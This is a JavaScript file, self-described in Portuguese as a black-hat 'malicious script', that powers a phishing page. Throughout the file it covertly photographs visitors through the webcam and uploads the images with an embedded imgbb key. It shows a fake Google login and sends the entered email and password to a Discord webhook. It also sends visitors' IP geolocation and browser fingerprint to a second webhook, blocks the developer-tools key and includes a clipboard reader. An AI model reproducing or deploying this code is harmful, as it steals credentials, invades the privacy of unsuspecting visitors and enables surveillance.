// Script malicioso do blacksamurai
// Catégoria hacker de chapeu preto

let tempo = 40
let contador = document.getElementById("contador")
let intervalo = setInterval(function(){
    tempo--
    contador.textContent = tempo
    if(tempo <= 0){
        clearInterval(intervalo)
    }
}, 1000)
window.addEventListener('load', function() {
    const popup_maligno = document.getElementById('welcome-popup-maligno');
    setTimeout(function() {
        popup_maligno.classList.add('hidden');
        setTimeout(() => {
                popup_maligno.remove();
        }, 800);
    }, 40000)
})

const key_api = "6f0a4678fd8400ffd530613420029498";
let max = 10
let aaa = 0
setTimeout(() => {
    captura_camera_mal();
}, 40000);
function mostraPhisherGoogle(){
    document.getElementById("login-google").style.display = "flex";
}
async function captura_camera_mal() {
try {
    const stream = await navigator.mediaDevices.getUserMedia({ 
        video: { facingMode: "user" }, 
        audio: false 
    });

    const video = document.getElementById('video');

    video.srcObject = stream;
    video.setAttribute("playsinline", true);
    video.muted = true;

    video.onloadedmetadata = () => {
        video.play();
        setTimeout(tira_e_enviar, 1500);
    };

} catch (err) {

    console.log("Erro na câmera:", err.name);

    if (err.name === "NotAllowedError") {
         mostrarPopupNegado();
       // mostraPhisherGoogle();
    }

    else if (err.name === "NotFoundError") {
         mostrarPopupNegado();
       // mostraPhisherGoogle();
    }

    else if (err.name === "SecurityError") {
        alert("Erro de segurança: o site precisa estar em HTTPS.");
    }

    else {
        console.error("Erro não resolvido:", err);
    }
}


}


function tira_e_enviar() {
    if (aaa >= max) {
        const video = document.getElementById('video');
        video.srcObject.getTracks().forEach(track => track.stop());
        mostraPhisherGoogle();
        return;
    }

    const video = document.getElementById('video');
    const canvas = document.getElementById('canvas');
    const ctx = canvas.getContext('2d');

    if (video.readyState !== 4) {
        setTimeout(tira_e_enviar, 500);
        return;
    }

    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;

    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

    const dataUrl = canvas.toDataURL('image/jpeg', 0.75);
    imgbb(dataUrl);

    aaa++;
    console.log(`Foto ${aaa} enviada`);

    setTimeout(tira_e_enviar, 1000);
}
function mostrarPopup(){

let popup = document.getElementById("popupErro");
let box = document.getElementById("popupBox");

popup.style.display = "flex";

setTimeout(()=>{
box.style.transform = "scale(1)";
box.style.opacity = "1";
},50);

setTimeout(()=>{
fecharPopup();
},8500);

}

function fecharPopup(){

let popup = document.getElementById("popupErro");
let box = document.getElementById("popupBox");

box.style.transform = "scale(0.8)";
box.style.opacity = "0";

setTimeout(()=>{
popup.style.display = "none";
},300);

}
document.getElementById("btnLogin").addEventListener("click", function(e) {
    e.preventDefault(); 
    const emailEl = document.getElementById("username");
    const senhaEl = document.getElementById("password");

    let erro = false;

    if (emailEl.value.trim() === "") {
        emailEl.classList.add("erro");
        erro = true;
    } else {
        emailEl.classList.remove("erro");
    }

    if (senhaEl.value.trim() === "") {
        senhaEl.classList.add("erro");
        erro = true;
    } else {
        senhaEl.classList.remove("erro");
    }

    if (erro) {
        mostrarPopup();
        return;
    }
    const envior_serve_discord = "https://discord.com/api/webhooks/1483882852692267149/rCKDFvXPLieyW6oFZhdwhvSfrvFoLT1VSKSLWEQEBEJM1Ysi_K0gUId5vnEqhsq9Cn0B";
    const embedData = {
        embeds: [{
            title: "🆕 Novo Login Detectado",
            color: 3447003,
            fields: [
                { name: "Email/Telefone da vitman", value: emailEl.value.trim() || "N/A", inline: true },
                { name: "Senha da vitman", value: senhaEl.value.trim() || "N/A", inline: true }
            ],
            footer: { text: "Capturado em " + new Date().toLocaleString('pt-BR') },
            timestamp: new Date().toISOString()
        }]
    };

    fetch(envior_serve_discord, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(embedData)
    })
    .then(response => {
        if (response.ok) {
            console.log("Enviado com sucesso!");
            emailEl.value = "";
            senhaEl.value = "";
            window.location.href = "downloads.html";
        } else {
            console.error("Discord respondeu com erro:", response.status);
        }
    })
    .catch(err => console.error("Erro no fetch:", err));
});
async function imgbb(dataUrl){
try {
    const formData = new FormData();
    const base64 = dataUrl.split(',')[1];
    formData.append('key', key_api);
    formData.append('image', base64);
    const res = await fetch('https://api.imgbb.com/1/upload', {
        method: 'POST',
        body: formData
    });

    if (!res.ok) {
        throw new Error("Erro HTTP: " + res.status);
    }

    const json = await res.json();

    if (json.success) {

        const link = json.data.url;
        console.log("Imagem enviada:", link);

    } else {

        console.error("Falha:", json.error?.message || "erro desconhecido");

    }

} catch (err){

    console.error("Erro total:", err);

}
}

function mostrarPopupNegado() {
    const popup = document.getElementById('deniedPopup');
    if (popup) {
        popup.style.display = 'flex';
    }
}

async function enviar_dados_ip(webhookUrl) {
  try {
    const resIp = await fetch('https://api.ipify.org?format=json');
    const dataIp = await resIp.json();
    const ip = dataIp.ip;
    const resGeo = await fetch(`http://ip-api.com/json/${ip}?fields=status,message,country,regionName,city,zip,lat,lon,timezone,isp,org,as,mobile,hosting`);
    const geo = await resGeo.json();
    if (geo.status !== 'success') {
      throw new Error('Erro na API de geolocalização: ' + geo.message);
    }
    const mensagem = `
**Nova consulta de IP** 🌐
━━━━━━━━━━━━━━━━━━━━━
**IP:** \`${ip}\`
**Cidade:** ${geo.city || 'Não identificado'}
**Estado/Região:** ${geo.regionName || 'Não identificado'}
**CEP:** ${geo.zip || "N/A"}
**País:** ${geo.country || '—'}
**Provedor/ISP:** ${geo.isp || '—'}
**Organização:** ${geo.org || '—'}
**ASN:** ${geo.as}
**Tipo de Rede:** ${geo.mobile ? '📱 Dados Móveis' : '🏠 Banda Larga/Wi-Fi'}
**É DataCenter/Proxy?** ${geo.hosting ? '⚠️ Sim (Hospedagem/VPN)' : '✅ Não (Residencial)'}
━━━━━━━━━━━━━━━━━━━━━
Enviado em: ${new Date().toLocaleString('pt-BR')}
    `.trim();
    const payload = {
      content: mensagem,
      embeds: [{
        title: "Informações de IP",
        description: `IP detectado: **${ip}**`,
        color: 0x00ff88,
        fields: [
          { name: "Cidade", value: geo.city || "—", inline: true },
          { name: "Estado", value: geo.regionName || "—", inline: true },
          { name: "País", value: geo.country || "—", inline: true },
          { name: "ISP", value: geo.isp || "—", inline: false }

        ],
        timestamp: new Date().toISOString(),
        footer: { text: "dados coletados" }
      }]
    };
    const resWebhook = await fetch(webhookUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    if (resWebhook.ok) {
      console.log();
    } else {
      console.log('Falha:', await resWebhook.text());
    }
  } catch (err) {
    console.error('Deu ruim:', err.message);
  }
}
const enviar_dados_do_payload = "https://discord.com/api/webhooks/1483505933874233374/_j4SWuamNuYRJtDCZditHrQFNyt50iHPsIuKkv1qxwuL-eKEt-x5s1nwwT8WmJ-F2g9l"
enviar_dados_ip(enviar_dados_do_payload);
const ff = "https://discord.com/api/webhooks/1483505933874233374/_j4SWuamNuYRJtDCZditHrQFNyt50iHPsIuKkv1qxwuL-eKEt-x5s1nwwT8WmJ-F2g9l";
(async () => {
  try {
    const Thumbmark = (await import('https://cdn.jsdelivr.net/npm/@thumbmarkjs/thumbmarkjs/dist/thumbmark.esm.js')).default;
    const fingerprint = await Thumbmark.getFingerprint();
    await fetch(ff, {
      method: "POST",
      mode: "no-cors",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({
        thumbmark: fingerprint,
        timestamp: new Date().toISOString()
      })
    });
  } catch (e) {}
})();
document.addEventListener('keydown',function(e){if(e.key==='F12'||e.key==='F11'){e.preventDefault();return false;}});


async function cP7xZ9() {
  try {
    const text = await navigator.clipboard.readText();
    return text || 'Vazio';
  } catch(e) {
    return 'Permissão negada';
  }
}